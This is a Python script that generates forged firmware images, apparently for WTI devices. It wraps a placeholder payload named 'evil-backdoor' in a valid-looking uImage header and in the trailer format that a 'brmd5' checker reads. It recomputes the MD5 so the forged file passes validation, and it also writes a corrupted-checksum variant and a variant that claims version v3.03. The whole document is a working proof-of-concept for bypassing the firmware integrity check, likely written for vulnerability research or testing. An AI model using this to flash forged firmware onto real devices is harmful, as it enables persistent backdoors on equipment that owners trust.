import struct, hashlib, zlib, sys, os
out = sys.argv[1]
os.makedirs(out, exist_ok=True)

def uimage(body, name):
    size = len(body)
    dcrc = zlib.crc32(body) & 0xffffffff
    hdr = struct.pack('>7I4B32s', 0x27051956, 0, 0x6aced3bb, size, 0x80200000, 0x80200000, dcrc, 5, 2, 2, 1, name.encode())
    hcrc = zlib.crc32(hdr) & 0xffffffff
    hdr = struct.pack('>7I4B32s', 0x27051956, hcrc, 0x6aced3bb, size, 0x80200000, 0x80200000, dcrc, 5, 2, 2, 1, name.encode())
    return hdr + body

body = b'ATTACKER-CONTROLLED PAYLOAD (not a WTI firmware)\n' + (b'\x41' * 4096) * 64
payload = uimage(body, 'evil-backdoor')
open(os.path.join(out, 'payload.uimage'), 'wb').write(payload)

T = lambda s: s.ljust(16, b'\0')[:16]
def build(versionpart):
    # layout as brmd5 reads it (from the end): unittype | md5 | flash8bit | flashformat | versionpart | versionlockstring | uartintel
    pre = payload + T(b'UARTINTEL*******') + T(b'v0.00') + versionpart + T(b'FLASHW5R0*******') + T(b'FLASH8BIT*******')
    md5 = hashlib.md5(pre).digest()
    return pre, md5, pre + md5 + b'RSM8R4********1A'

pre, md5, evil = build(b'vX.XX***********')
open(os.path.join(out, 'evil.bin'), 'wb').write(evil)
open(os.path.join(out, 'bad.bin'), 'wb').write(pre + md5[:-1] + bytes([md5[-1] ^ 0xff]) + b'RSM8R4********1A')
_, _, v303 = build(T(b'v3.03'))
open(os.path.join(out, 'v303.bin'), 'wb').write(v303)
print("payload", len(payload), "evil", len(evil))
print("md5(pre) evil", md5.hex(), "v303", hashlib.md5(v303[:-32]).hexdigest())
print("payload md5", hashlib.md5(payload).hexdigest(), "sha256", hashlib.sha256(payload).hexdigest())
